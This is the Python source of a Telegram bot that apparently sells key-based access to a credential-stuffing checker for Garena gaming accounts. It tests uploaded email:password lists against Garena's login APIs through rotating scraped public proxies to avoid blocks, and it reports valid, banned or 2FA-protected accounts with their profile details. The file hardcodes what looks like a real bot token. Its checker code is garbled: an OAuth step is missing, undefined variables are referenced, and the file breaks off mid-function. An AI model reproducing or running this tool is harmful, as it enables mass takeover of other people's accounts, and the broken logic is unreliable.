import os
import json
import uuid
import asyncio
import logging
import requests
import time
from datetime import datetime, timezone, timedelta
from io import BytesIO
from telegram import Update, InputFile
from telegram.ext import ApplicationBuilder, CommandHandler, MessageHandler, filters, CallbackContext

logging.basicConfig(
    format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
    level=logging.INFO,
)

# ============================
# Config
# ============================
BOT_TOKEN  = os.getenv("BOT_TOKEN", "8917368310:AAEn37Xx2OO-7qGb4f1ljtvIVMPKEICXSHQ")
ADMIN_ID   = int(os.getenv("ADMIN_ID", "8069463825"))

MAX_BULK_WORKERS = 1   # single-thread for accuracy
MAX_BULK_LINES   = 10_000
PROGRESS_EVERY   = 5

STATS_FILE    = "data/stats.json"
KEYS_FILE     = "data/keys.json"
USERS_FILE    = "data/users.json"
PROXIES_FILE  = "proxies.txt"
SETTINGS_FILE = "data/settings.json"

# Valid key durations
KEY_DURATIONS = {
    "1d":       1,
    "7d":       7,
    "30d":      30,
    "lifetime": None,
}

# API URLs
GARENA_SSO_LOGIN  = "https://sso.garena.com/api/login"
ACCOUNT_INIT_URL  = "https://account.garena.com/api/account/init"
OAUTH_TOKEN_URL   = "https://authgop.garena.com/oauth/token/grant"

# Garena SSO error codes
# BAD  = definitively wrong credentials / account does not exist
_SSO_BAD_CODES = {
    "10001",   # wrong password
    "10002",   # account does not exist
    "10011",   # account not found
    "10012",   # invalid username
}

# 2FA  = password correct, OTP/verification required → HIT
_SSO_2FA_CODES = {
    "10017",   # OTP required (email)
    "10018",   # OTP required (phone)
    "10019",   # email verification required
    "10020",   # 2FA / authenticator required
    "otp_required", "two_factor_required", "mfa_required",
}

# BANNED / suspended → credentials valid → HIT
_SSO_BANNED_CODES = {
    "10013",   # account banned
    "10014",   # account suspended
    "10015",   # account locked
    "10016",   # account deleted / disabled
    "account_banned", "account_suspended", "account_locked",
}

LOGIN_HEADERS = {
    "User-Agent": "Mozilla/5.0 (Linux; Android 15; Lenovo TB-9707F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Mobile Safari/537.36",
    "Content-Type": "application/x-www-form-urlencoded",
    "Referer": "https://auth.garena.com/",
    "x-requested-with": "com.garena.game.codm",
    "Accept": "application/json, text/plain, */*",
}

ACCOUNT_HEADERS = {
    "accept": "application/json, text/plain, */*",
    "user-agent": "Mozilla/5.0 (Linux; Android 15; Lenovo TB-9707F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Mobile Safari/537.36",
    "referer": "https://auth.garena.com/",
    "x-requested-with": "com.garena.game.codm",
}


# ============================
# Data helpers
# ============================

def _ensure_dirs():
    os.makedirs("data", exist_ok=True)


def _load_json(path: str, default: dict) -> dict:
    _ensure_dirs()
    if os.path.exists(path):
        try:
            with open(path, "r") as f:
                return json.load(f)
        except Exception:
            pass
    return dict(default)


def _save_json(path: str, data: dict) -> None:
    _ensure_dirs()
    with open(path, "w") as f:
        json.dump(data, f, indent=2)


# ============================
# Stats
# ============================

_STATS_DEFAULT = {
    "total_checked": 0,
    "total_hits": 0,
    "total_bad": 0,
    "total_errors": 0,
    "single_checks": 0,
    "bulk_jobs": 0,
    "bulk_accounts_checked": 0,
    "started_at": None,
    "last_check_at": None,
}

_stats_lock = asyncio.Lock()
_stats = _load_json(STATS_FILE, _STATS_DEFAULT)
for _k, _v in _STATS_DEFAULT.items():
    _stats.setdefault(_k, _v)
if not _stats.get("started_at"):
    _stats["started_at"] = datetime.now(timezone.utc).isoformat()
    _save_json(STATS_FILE, _stats)


async def _update_stats(**kwargs) -> None:
    async with _stats_lock:
        for key, delta in kwargs.items():
            if key in _stats and isinstance(_stats[key], int):
                _stats[key] += delta
        _stats["last_check_at"] = datetime.now(timezone.utc).isoformat()
        _save_json(STATS_FILE, _stats)


# ============================
# Key store
# ============================

_keys_lock  = asyncio.Lock()
_users_lock = asyncio.Lock()


def _load_keys() -> dict:
    return _load_json(KEYS_FILE, {})


def _load_users() -> dict:
    return _load_json(USERS_FILE, {})


def _save_keys(keys: dict) -> None:
    _save_json(KEYS_FILE, keys)


def _save_users(users: dict) -> None:
    _save_json(USERS_FILE, users)


def _gen_key_str() -> str:
    """Generate a readable key like ABCD-EF12-GH34-IJ56."""
    chars = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
    parts = ["".join([chars[int(c, 16) % len(chars)] for c in uuid.uuid4().hex[i:i+4]]) for i in range(0, 16, 4)]
    return "-".join(parts)


def _now_iso() -> str:
    return datetime.now(timezone.utc).isoformat()


def _expires_iso(days: int | None) -> str | None:
    if days is None:
        return None
    return (datetime.now(timezone.utc) + timedelta(days=days)).isoformat()


def _is_key_expired(expires_at: str | None) -> bool:
    if expires_at is None:
        return False
    try:
        return datetime.fromisoformat(expires_at) < datetime.now(timezone.utc)
    except Exception:
        return True


# ============================
# Access control
# ============================

async def _has_access(user_id: int) -> tuple[bool, str]:
    """
    Returns (allowed: bool, reason: str).
    Admin always has access.
    """
    if user_id == ADMIN_ID:
        return True, "admin"

    async with _users_lock:
        users = _load_users()

    uid = str(user_id)
    if uid not in users:
        return False, "no_key"

    user = users[uid]

    if user.get("banned"):
        return False, "banned"

    if _is_key_expired(user.get("expires_at")):
        return False, "expired"

    return True, "ok"


# ============================
# Settings store
# ============================

_settings_lock = asyncio.Lock()

def _load_settings() -> dict:
    if os.path.exists(SETTINGS_FILE):
        try:
            with open(SETTINGS_FILE, "r") as f:
                return json.load(f)
        except Exception:
            pass
    return {}

def _save_settings(data: dict) -> None:
    with open(SETTINGS_FILE, "w") as f:
        json.dump(data, f, indent=2)


# ============================
# Proxy store
# ============================

# Public proxy sources — raw text, one ip:port per line
PROXY_SOURCES = [
    "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-http.txt",
]

PROXY_TEST_URL    = "http://httpbin.org/ip"
PROXY_TEST_TIMEOUT = 8    # seconds per proxy test
PROXY_TEST_WORKERS = 50   # concurrent test threads

_proxies_lock = asyncio.Lock()
_proxy_index  = 0   # round-robin cursor


def _load_proxies() -> list[str]:
    if os.path.exists(PROXIES_FILE):
        try:
            with open(PROXIES_FILE, "r") as f:
                return [l.strip() for l in f if l.strip()]
        except Exception:
            pass
    return []


def _save_proxies(proxies: list[str]) -> None:
    with open(PROXIES_FILE, "w") as f:
        f.write("\n".join(proxies))


def _normalise_proxy(raw: str) -> str | None:
    """
    Accept these formats and return a full URL string:
      http://ip:port
      https://ip:port
      socks4://ip:port
      socks5://ip:port
      http://user:pass@ip:port
      ip:port          → prefixed with http://
      user:pass@ip:port → prefixed with http://
    Returns None if the string doesn't look like a proxy.
    """
    raw = raw.strip()
    if not raw:
        return None
    schemes = ("http://", "https://", "socks4://", "socks5://")
    if any(raw.startswith(s) for s in schemes):
        return raw
    # bare ip:port  or  user:pass@ip:port
    parts = raw.split(":")
    if len(parts) >= 2:
        return "http://" + raw
    return None


def _get_proxy_dict() -> dict | None:
    """Return a requests-compatible proxy dict for the next proxy in rotation."""
    global _proxy_index
    proxies = _load_proxies()
    if not proxies:
        return None
    proxy_url = proxies[_proxy_index % len(proxies)]
    _proxy_index = (_proxy_index + 1) % len(proxies)
    return {"http": proxy_url, "https": proxy_url}


async def _fetch_from_source(session, url: str) -> list[str]:
    """Fetch raw proxy list from a single URL. Returns normalised proxy strings."""
    try:
        resp = await asyncio.to_thread(
            lambda: session.get(url, timeout=15)
        )
        if not resp.ok:
            return []
        lines = resp.text.splitlines()
        result = []
        for line in lines:
            norm = _normalise_proxy(line.strip())
            if norm:
                result.append(norm)
        return result
    except Exception:
        return []


async def fetch_all_proxy_sources() -> tuple[list[str], dict[str, int]]:
    """
    Fetch proxies from all PROXY_SOURCES concurrently.
    Returns (deduplicated_list, source_counts).
    """
    import requests as _req
    session = _req.Session()
    session.headers["User-Agent"] = "Mozilla/5.0"

    tasks = [_fetch_from_source(session, url) for url in PROXY_SOURCES]
    results = await asyncio.gather(*tasks)

    seen     = set()
    combined = []
    counts   = {}
    for url, batch in zip(PROXY_SOURCES, results):
        source_name = url.split("/")[2]   # domain only
        new = [p for p in batch if p not in seen]
        seen.update(new)
        combined.extend(new)
        counts[source_name] = len(new)

    return combined, counts


def _test_proxy_sync(proxy_url: str) -> bool:
    """Test a single proxy. Returns True if alive."""
    try:
        r = requests.get(
            PROXY_TEST_URL,
            proxies={"http": proxy_url, "https": proxy_url},
            timeout=PROXY_TEST_TIMEOUT,
        )
        return r.ok
    except Exception:
        return False


# ============================
# Auto-proxy scheduler
# ============================

_autoproxy_task: asyncio.Task | None = None


def _parse_interval(raw: str) -> int | None:
    """
    Parse a human interval like '6h', '12h', '1d', '30m', or bare '6' (hours).
    Returns minutes, or None if unparseable.
    """
    raw = raw.strip().lower()
    try:
        if raw.endswith("d"):
            return int(raw[:-1]) * 24 * 60
        if raw.endswith("h"):
            return int(raw[:-1]) * 60
        if raw.endswith("m"):
            return int(raw[:-1])
        return int(raw) * 60      # bare number → hours
    except (ValueError, IndexError):
        return None


async def _run_auto_proxy_cycle(bot) -> str:
    """
    One full fetch+test cycle.
    Returns a human-readable summary string.
    """
    # Fetch
    fetched, counts = await fetch_all_proxy_sources()
    async with _proxies_lock:
        existing  = set(_load_proxies())
        new_only  = [p for p in fetched if p not in existing]
        merged    = list(existing) + new_only
        _save_proxies(merged)
    added = len(new_only)

    # Test
    if not merged:
        return "⚠️ No proxies to test after fetch."

    loop      = asyncio.get_event_loop()
    semaphore = asyncio.Semaphore(PROXY_TEST_WORKERS)

    async def _test_one(p: str) -> bool:
        async with semaphore:
            return await loop.run_in_executor(None, _test_proxy_sync, p)

    results = await asyncio.gather(*[_test_one(p) for p in merged])
    alive   = [p for p, ok in zip(merged, results) if ok]
    dead    = len(merged) - len(alive)

    async with _proxies_lock:
        _save_proxies(alive)

    pct = f"{(len(alive) / len(merged) * 100):.1f}%" if merged else "0%"
    now = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M UTC")
    return (
        f"🔄 *Auto-Proxy Refresh* — `{now}`\n"
        f"{'─' * 28}\n"
        f"📥 Fetched:  `{len(fetched):,}` (from {len(PROXY_SOURCES)} sources)\n"
        f"➕ Added:    `{added:,}` new\n"
        f"🟢 Alive:    `{len(alive):,}`  ({pct})\n"
        f"🔴 Dead:     `{dead:,}` removed\n"
        f"📋 Total:    `{len(alive):,}` proxies"
    )


async def _auto_proxy_loop(bot, interval_minutes: int):
    """Background coroutine — runs fetch+test every `interval_minutes`."""
    while True:
        await asyncio.sleep(interval_minutes * 60)
        try:
            summary = await _run_auto_proxy_cycle(bot)
            await bot.send_message(
                chat_id=ADMIN_ID,
                text=summary,
                parse_mode="Markdown",
            )
        except asyncio.CancelledError:
            raise
        except Exception as e:
            try:
                await bot.send_message(
                    chat_id=ADMIN_ID,
                    text=f"⚠️ *Auto-proxy cycle error:*\n`{e}`",
                    parse_mode="Markdown",
                )
            except Exception:
                pass


def _start_autoproxy_task(bot, interval_minutes: int):
    """Cancel any existing task and start a fresh one."""
    global _autoproxy_task
    if _autoproxy_task and not _autoproxy_task.done():
        _autoproxy_task.cancel()
    _autoproxy_task = asyncio.create_task(
        _auto_proxy_loop(bot, interval_minutes)
    )


# ============================
# Checker
# ============================

def _extract_sso_error(j: dict) -> tuple[str, str]:
    """
    Returns (err_code: str, err_msg: str) from any Garena SSO/OAuth JSON shape.
    err_code is always a string (may be empty).
    """
    # Shape 1:  {"error": {"code": 10001, "msg": "..."}}
    err = j.get("error")
    if isinstance(err, dict):
        return str(err.get("code", "")), str(err.get("msg", ""))
    # Shape 2:  {"error": "invalid_credentials"}
    if isinstance(err, str) and err:
        return err, err
    # Shape 3:  {"error_code": "10001", "error_message": "..."}
    code = str(j.get("error_code", "") or j.get("errorCode", ""))
    msg  = str(j.get("error_message", "") or j.get("message", ""))
    return code, msg


def check_account_sync(email: str, password: str) -> dict:
    import re as _re
    email    = email.strip()
    password = password.strip()
    proxy    = _get_proxy_dict()

    session = requests.Session()
    session.headers.update(LOGIN_HEADERS)
    if proxy:
        session.proxies.update(proxy)

    def _post(url, data, timeout=25):
        for attempt in range(2):
            try:
                return session.post(url, data=data, timeout=timeout)
            except (requests.exceptions.Timeout,
                    requests.exceptions.ConnectionError,
                    requests.exceptions.ProxyError):
                if attempt == 1:
                    return None
            except Exception:
                return None
        return None

    def _get(url, params=None, timeout=15):
        try:
            return session.get(url, params=params, timeout=timeout)
        except Exception:
            return None

    # ── Step 0: Auto-fetch pre-login token ───────────────────────────────
    # Garena SSO requires an initialised session (cookies) and in some regions
    # a signed request_token embedded in the login page.  Fetching the universal
    # login page populates both automatically.
    request_token = ""
    pre = _get(
        "https://sso.garena.com/universal/login",
        params={
            "app_id":       "10017",
            "redirect_url": "https://shop.garena.sg",
            "locale":       "en",
            "format":       "popup",
            "auto_login":   "false",
        },
        timeout=12,
    )
    if pre is not None:
        # Some Garena regions embed the request_token in JSON inside the HTML
        m = _re.search(r'"request_token"\s*:\s*"([^"]+)"', pre.text or "")
        if m:
            request_token = m.group(1)
        # Or returned directly as JSON
        if not request_token:
            try:
                pj = pre.json()
                request_token = pj.get("request_token", "")
            except Exception:
                pass

    # ── Step 1: Garena SSO primary login ─────────────────────────────────
    login_payload = {
        "app_id":    "10017",
        "username":  email,
        "password":  password,
        "format":    "json",
        "device_id": uuid.uuid4().hex,
    }
    if request_token:
        login_payload["request_token"] = request_token

    sso_resp = _post(GARENA_SSO_LOGIN, login_payload)
    if sso_resp is None:
        return {"status": "error", "email": email, "password": password, "reason": "timeout"}

    try:
        sso = sso_resp.json()
    except Exception:
        return {"status": "error", "email": email, "password": password, "reason": "parse_error"}

    # All the field names Garena uses for the session token across API versions
    token = (sso.get("token") or sso.get("access_token") or
             sso.get("open_id_token") or sso.get("openIdToken") or "")
    uid   = str(sso.get("uid") or sso.get("user_id") or sso.get("openId") or "")
    uname = sso.get("username") or sso.get("name") or ""
    rgn   = sso.get("region") or sso.get("country") or ""
    err_code, _err_msg = _extract_sso_error(sso)

    # ── Step 2: Classify SSO result ───────────────────────────────────────
    # login_ok when we have a usable token OR uid with no error code
    login_ok  = bool(token) or (bool(uid) and not err_code)
    is_2fa    = (err_code in _SSO_2FA_CODES
                 or bool(sso.get("require_otp")) or bool(sso.get("otp_required"))
                 or bool(sso.get("needOTP")))
    is_banned = err_code in _SSO_BANNED_CODES
    is_bad    = err_code in _SSO_BAD_CODES

    if not login_ok:
        if is_2fa:
            return {
                "status": "hit", "email": email, "password": password,
                "uid": uid or "N/A", "nickname": uname or "N/A",
                "level": "N/A", "region": rgn or "N/A",
                "email_verified": "N/A", "phone_verified": "N/A",
                "note": "🔐 2FA/OTP enabled",
            }
        if is_banned:
            return {
                "status": "hit", "email": email, "password": password,
                "uid": uid or "N/A", "nickname": uname or "N/A",
                "level": "N/A", "region": rgn or "N/A",
                "email_verified": "N/A", "phone_verified": "N/A",
                "note":"🚫 Account banned/suspended",
                }
            if oauth_code in _SSO_BAD_CODES:
                return {"status": "bad", "email": email, "password": password}
            # Unknown / rate-limit / CAPTCHA → ERROR, not BAD
            reason = f"sso={err_code or 'none'} oauth={oauth_code or 'none'}"
            return {"status": "error", "email": email, "password": password, "reason": reason}

        # OAuth succeeded — use its token/uid
        token = oauth_token
        uid   = oauth_uid or uid

    # ── Step 4: Fetch Garena account details ──────────────────────────────
    acct_hdrs = ACCOUNT_HEADERS.copy()
    acct_hdrs["Authorization"] = f"Bearer {token}"
    acct_hdrs["token"]         = token

    info = {}
    r = _get(ACCOUNT_INIT_URL, timeout=20)
    # /init requires auth headers, use session directly
    try:
        ri = session.get(ACCOUNT_INIT_URL, headers=acct_hdrs, timeout=20)
        if ri.ok:
            info = ri.json() or {}
    except Exception:
        pass

    # Profile endpoint for richer data
    social = {}
    try:
        rp = session.get(
            "https://account.garena.com/api/account/profile",
            headers=acct_hdrs, timeout=15,
        )
        if rp.ok:
            social = rp.json() or {}
    except Exception:
        pass

    nickname  = (info.get("nickname") or social.get("nickname")
                 or uname or social.get("name") or "N/A")
    uid_out   = (info.get("uid") or social.get("uid") or uid or "N/A")
    level_out = (info.get("level") or social.get("level") or "N/A")
    rgn_out   = (info.get("region") or rgn or social.get("region") or "N/A")
    email_v   = info.get("email_verified", social.get("email_verified", "N/A"))
    phone_v   = info.get("phone_verified", social.get("phone_verified", "N/A"))

    return {
        "status":         "hit",
        "email":          email,
        "password":       password,
        "nickname":       nickname,
        "uid":            uid_out,
        "level":          level_out,
        "region":         rgn_out,
        "email_verified": email_v,
        "phone_verified": phone_v,
        "note":           "",
    }


# ============================
# Formatting helpers
# ============================

def _fmt_dt(iso: str | None) -> str:
    if not iso:
        return "Never"
    try:
        return datetime.fromisoformat(iso).strftime("%Y-%m-%d %H:%M UTC")
    except Exception:
        return str(iso)


def _hit_rate(hits: int, total: int) -> str:
    if total == 0:
        return "0.00%"
    return f"{hits / total * 100:.2f}%"


def _key_type_label(days: int | None) -> str:
    if days is None:
        return "♾ Lifetime"
    return f"📅 {days}d"


# ============================
# User-facing handlers
# ============================

async def cmd_start(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    allowed, reason = await _has_access(user_id)

    banner_path = "data/banner.png"

    if user_id == ADMIN_ID:
        caption = (
            "👑 *ADRIAN CHECKER BOT — Admin Panel*\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "🔑 *Key Management*\n"
            "`/genkey <1d|7d|30d|lifetime> [amount]`\n"
            "`/listkeys` · `/revokekey <KEY>`\n\n"
            "👤 *User Management*\n"
            "`/listusers` · `/userinfo <id>` · `/ban <id>` · `/unban <id>`\n"
            "`/broadcast <msg>`\n\n"
            "🌐 *Proxy Management*\n"
            "`/autoproxy on <6h|12h|24h>` · `/autoproxy off|now|status`\n"
            "`/getproxies [limit]` · `/testproxies`\n"
            "`/addproxy <proxy>` · `/listproxies` · `/clearproxies`\n"
            "_(or upload a_ `proxies.txt` _file)_\n\n"
            "📊 *Bot*\n"
            "`/stats` · `/resetstats`"
        )
        if os.path.exists(banner_path):
            with open(banner_path, "rb") as f:
                await update.message.reply_photo(photo=f, caption=caption, parse_mode="Markdown")
        else:
            await update.message.reply_text(caption, parse_mode="Markdown")
        return

    if not allowed:
        caption = (
            "🎯 *ADRIAN CHECKER BOT*\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "🔐 This bot is *key-protected*.\n\n"
            "To get access, contact the admin and\n"
            "activate your key with:\n"
            "`/activate <YOUR_KEY>`"
        )
        if os.path.exists(banner_path):
            with open(banner_path, "rb") as f:
                await update.message.reply_photo(photo=f, caption=caption, parse_mode="Markdown")
        else:
            await update.message.reply_text(caption, parse_mode="Markdown")
        return

    async with _users_lock:
        users = _load_users()
    user = users.get(str(user_id), {})
    expires    = user.get("expires_at")
    expiry_str = "♾ *Lifetime*" if not expires else f"⏳ Expires: `{_fmt_dt(expires)}`"

    caption = (
        "🎯 *ADRIAN CHECKER BOT*\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"✅ Access: {expiry_str}\n\n"
        "🔍 *Single Check*\n"
        "`/check email:password`\n"
        "`/check username:password`\n\n"
        "📂 *Bulk Check*\n"
        "Send a `.txt` file (one `login:pass` per line)\n"
        "or use `/bulkcheck` for instructions\n\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "`/mykey` — key info  ·  `/stats` — statistics"
    )
    if os.path.exists(banner_path):
        with open(banner_path, "rb") as f:
            await update.message.reply_photo(photo=f, caption=caption, parse_mode="Markdown")
    else:
        await update.message.reply_text(caption, parse_mode="Markdown")


async def cmd_activate(update: Update, context: CallbackContext):
    user = update.message.from_user
    uid  = str(user.id)
    args = context.args

    if not args:
        await update.message.reply_text("Usage: `/activate <KEY>`", parse_mode="Markdown")
        return

    key_str = args[0].strip().upper()

    async with _keys_lock:
        keys = _load_keys()

        if key_str not in keys:
            await update.message.reply_text("❌ Invalid key. Check the key and try again.")
            return

        key_data = keys[key_str]

        if key_data.get("used_by"):
            await update.message.reply_text("❌ This key has already been used.")
            return

        days     = key_data.get("days")
        expires  = _expires_iso(days)

        key_data["used_by"] = user.id
        key_data["used_at"] = _now_iso()
        keys[key_str] = key_data
        _save_keys(keys)

    async with _users_lock:
        users = _load_users()
        users[uid] = {
            "username":     user.username or "",
            "first_name":   user.first_name or "",
            "key":          key_str,
            "activated_at": _now_iso(),
            "expires_at":   expires,
            "banned":       False,
        }
        _save_users(users)

    expiry_str = "♾ Lifetime" if not expires else _fmt_dt(expires)
    await update.message.reply_text(
        "🎯 *ADRIAN CHECKER BOT*\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        "✅ *Key activated successfully!*\n\n"
        f"🔑 Key: `{key_str}`\n"
        f"⏳ Expires: `{expiry_str}`\n\n"
        "Send `/start` to open the main menu.",
        parse_mode="Markdown",
    )


async def cmd_mykey(update: Update, context: CallbackContext):
    uid = str(update.message.from_user.id)

    if update.message.from_user.id == ADMIN_ID:
        await update.message.reply_text("👑 You are the admin — no key needed.")
        return

    async with _users_lock:
        users = _load_users()

    if uid not in users:
        await update.message.reply_text(
            "❌ No active key found. Use `/activate <key>` to get access.",
            parse_mode="Markdown",
        )
        return

    u = users[uid]
    expires   = u.get("expires_at")
    activated = _fmt_dt(u.get("activated_at"))
    key_str   = u.get("key", "N/A")

    if _is_key_expired(expires):
        status = "🔴 *Expired*"
    elif u.get("banned"):
        status = "🚫 *Banned*"
    else:
        status = "🟢 *Active*"

    expiry_str = "♾ Lifetime" if not expires else _fmt_dt(expires)

    await update.message.reply_text(
        "🎯 *ADRIAN CHECKER BOT*\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        "🔑 *Your Key Info*\n\n"
        f"Key:       `{key_str}`\n"
        f"Status:    {status}\n"
        f"Activated: `{activated}`\n"
        f"Expires:   `{expiry_str}`",
        parse_mode="Markdown",
    )


# ============================
# Admin handlers
# ============================

def _admin_only(func):
    async def wrapper(update: Update, context: CallbackContext):
        if update.message.from_user.id != ADMIN_ID:
            await update.message.reply_text("🚫 Admin only.")
            return
        return await func(update, context)
    wrapper.__name__ = func.__name__
    return wrapper


@_admin_only
async def cmd_genkey(update: Update, context: CallbackContext):
    args = context.args
    if not args or args[0] not in KEY_DURATIONS:
        await update.message.reply_text(
            "Usage: `/genkey <1d|7d|30d|lifetime> [amount]`\n"
            "Example: `/genkey 7d 5`",
            parse_mode="Markdown",
        )
        return

    key_type = args[0]
    days     = KEY_DURATIONS[key_type]
    amount   = 1
    if len(args) >= 2:
        try:
            amount = max(1, min(int(args[1]), 50))
        except ValueError:
            await update.message.reply_text("❌ Amount must be a number (1–50).")
            return

    async with _keys_lock:
        keys = _load_keys()
        new_keys = []
        for _ in range(amount):
            k = _gen_key_str()
            while k in keys:
                k = _gen_key_str()
            keys[k] = {
                "type":       key_type,
                "days":       days,
                "created_at": _now_iso(),
                "used_by":    None,
                "used_at":    None,
            }
            new_keys.append(k)
        _save_keys(keys)

    label   = _key_type_label(days)
    keys_str = "\n".join([f"`{k}`" for k in new_keys])
    await update.message.reply_text(
        f"✅ *{amount} key(s) generated* — {label}\n\n"
        f"{keys_str}",
        parse_mode="Markdown",
    )


@_admin_only
async def cmd_listkeys(update: Update, context: CallbackContext):
    async with _keys_lock:
        keys = _load_keys()

    unused = {k: v for k, v in keys.items() if not v.get("used_by")}
    used   = {k: v for k, v in keys.items() if v.get("used_by")}

    if not keys:
        await update.message.reply_text("📭 No keys generated yet.")
        return

    lines = [f"🗝 *Key List*  ({len(unused)} unused / {len(used)} used)\n{'─' * 28}"]

    if unused:
        lines.append("*Unused:*")
        for k, v in list(unused.items())[:20]:
            lines.append(f"  `{k}` — {_key_type_label(v.get('days'))}")
        if len(unused) > 20:
            lines.append(f"  _...and {len(unused) - 20} more_")

    if used:
        lines.append("\n*Used:*")
        for k, v in list(used.items())[:10]:
            lines.append(f"  `{k}` — {_key_type_label(v.get('days'))} — by `{v.get('used_by')}`")
        if len(used) > 10:
            lines.append(f"  _...and {len(used) - 10} more_")

    await update.message.reply_text("\n".join(lines), parse_mode="Markdown")


@_admin_only
async def cmd_revokekey(update: Update, context: CallbackContext):
    if not context.args:
        await update.message.reply_text("Usage: `/revokekey <KEY>`", parse_mode="Markdown")
        return

    key_str = context.args[0].strip().upper()

    async with _keys_lock:
        keys = _load_keys()
        if key_str not in keys:
            await update.message.reply_text("❌ Key not found.")
            return
        used_by = keys[key_str].get("used_by")
        del keys[key_str]
        _save_keys(keys)

    # Also remove from users if already activated
    if used_by:
        async with _users_lock:
            users = _load_users()
            uid = str(used_by)
            if uid in users and users[uid].get("key") == key_str:
                del users[uid]
                _save_users(users)
        await update.message.reply_text(
            f"✅ Key `{key_str}` revoked and user `{used_by}` removed.",
            parse_mode="Markdown",
        )
    else:
        await update.message.reply_text(f"✅ Key `{key_str}` revoked.", parse_mode="Markdown")


@_admin_only
async def cmd_listusers(update: Update, context: CallbackContext):
    async with _users_lock:
        users = _load_users()

    if not users:
        await update.message.reply_text("📭 No users yet.")
        return

    lines = [f"👥 *Users* ({len(users)} total)\n{'─' * 28}"]
    for uid, u in list(users.items())[:30]:
        expires   = u.get("expires_at")
        expired   = _is_key_expired(expires)
        banned    = u.get("banned", False)
        name      = u.get("first_name") or u.get("username") or uid

        if banned:
            icon = "🚫"
        elif expired:
            icon = "🔴"
        else:
            icon = "🟢"

        expiry_str = "lifetime" if not expires else _fmt_dt(expires)
        lines.append(f"{icon} `{uid}` — {name} — {expiry_str}")

    if len(users) > 30:
        lines.append(f"_...and {len(users) - 30} more_")

    await update.message.reply_text("\n".join(lines), parse_mode="Markdown")


@_admin_only
async def cmd_userinfo(update: Update, context: CallbackContext):
    if not context.args:
        await update.message.reply_text("Usage: `/userinfo <user_id>`", parse_mode="Markdown")
        return

    uid = context.args[0].strip()

    async with _users_lock:
        users = _load_users()

    if uid not in users:
        await update.message.reply_text("❌ User not found.")
        return

    u       = users[uid]
    expires = u.get("expires_at")
    expired = _is_key_expired(expires)
    banned  = u.get("banned", False)

    if banned:
        status = "🚫 Banned"
    elif expired:
        status = "🔴 Expired"
    else:
        status = "🟢 Active"

    await update.message.reply_text(
        f"👤 *User Info*\n"
        f"{'─' * 26}\n"
        f"ID:         `{uid}`\n"
        f"Name:       {u.get('first_name', 'N/A')}\n"
        f"Username:   @{u.get('username', 'N/A')}\n"
        f"Status:     {status}\n"
        f"Key:        `{u.get('key', 'N/A')}`\n"
        f"Activated:  `{_fmt_dt(u.get('activated_at'))}`\n"
        f"Expires:    `{'Lifetime' if not expires else _fmt_dt(expires)}`",
        parse_mode="Markdown",
    )


@_admin_only
async def cmd_ban(update: Update, context: CallbackContext):
    if not context.args:
        await update.message.reply_text("Usage: `/ban <user_id>`", parse_mode="Markdown")
        return
    uid = context.args[0].strip()
    async with _users_lock:
        users = _load_users()
        if uid not in users:
            await update.message.reply_text("❌ User not found.")
            return
        users[uid]["banned"] = True
        _save_users(users)
    await update.message.reply_text(f"🚫 User `{uid}` has been banned.", parse_mode="Markdown")
    try:
        await context.bot.send_message(chat_id=int(uid), text="🚫 Your access has been revoked by the admin.")
    except Exception:
        pass


@_admin_only
async def cmd_unban(update: Update, context: CallbackContext):
    if not context.args:
        await update.message.reply_text("Usage: `/unban <user_id>`", parse_mode="Markdown")
        return
    uid = context.args[0].strip()
    async with _users_lock:
        users = _load_users()
        if uid not in users:
            await update.message.reply_text("❌ User not found.")
            return
        users[uid]["banned"] = False
        _save_users(users)
    await update.message.reply_text(f"✅ User `{uid}` has been unbanned.", parse_mode="Markdown")
    try:
        await context.bot.send_message(chat_id=int(uid), text="✅ Your access has been restored.")
    except Exception:
        pass


@_admin_only
async def cmd_broadcast(update: Update, context: CallbackContext):
    if not context.args:
        await update.message.reply_text("Usage: `/broadcast <message>`", parse_mode="Markdown")
        return

    msg = " ".join(context.args)

    async with _users_lock:
        users = _load_users()

    sent = 0
    failed = 0
    for uid, u in users.items():
        if u.get("banned"):
            continue
        try:
            await context.bot.send_message(
                chat_id=int(uid),
                text=f"📢 *Message from Admin:*\n\n{msg}",
                parse_mode="Markdown",
            )
            sent += 1
        except Exception:
            failed += 1

    await update.message.reply_text(
        f"📢 Broadcast complete.\n✅ Sent: {sent}  |  ❌ Failed: {failed}"
    )


@_admin_only
async def cmd_addproxy(update: Update, context: CallbackContext):
    if not context.args:
        await update.message.reply_text(
            "Usage: `/addproxy <proxy>`\n\n"
            "Supported formats:\n"
            "`http://ip:port`\n"
            "`socks5://ip:port`\n"
            "`http://user:pass@ip:port`\n"
            "`ip:port` _(auto-prefixed as http)_\n\n"
            "Or upload a `.txt` file with one proxy per line.",
            parse_mode="Markdown",
        )
        return

    raw = " ".join(context.args).strip()
    normalised = _normalise_proxy(raw)
    if not normalised:
        await update.message.reply_text("❌ Could not parse that proxy. Check the format and try again.")
        return

    async with _proxies_lock:
        proxies = _load_proxies()
        if normalised in proxies:
            await update.message.reply_text(f"⚠️ Proxy already in list: `{normalised}`", parse_mode="Markdown")
            return
        proxies.append(normalised)
        _save_proxies(proxies)

    await update.message.reply_text(
        f"✅ Proxy added.\n`{normalised}`\n\n📋 Total proxies: *{len(proxies)}*",
        parse_mode="Markdown",
    )


@_admin_only
async def cmd_listproxies(update: Update, context: CallbackContext):
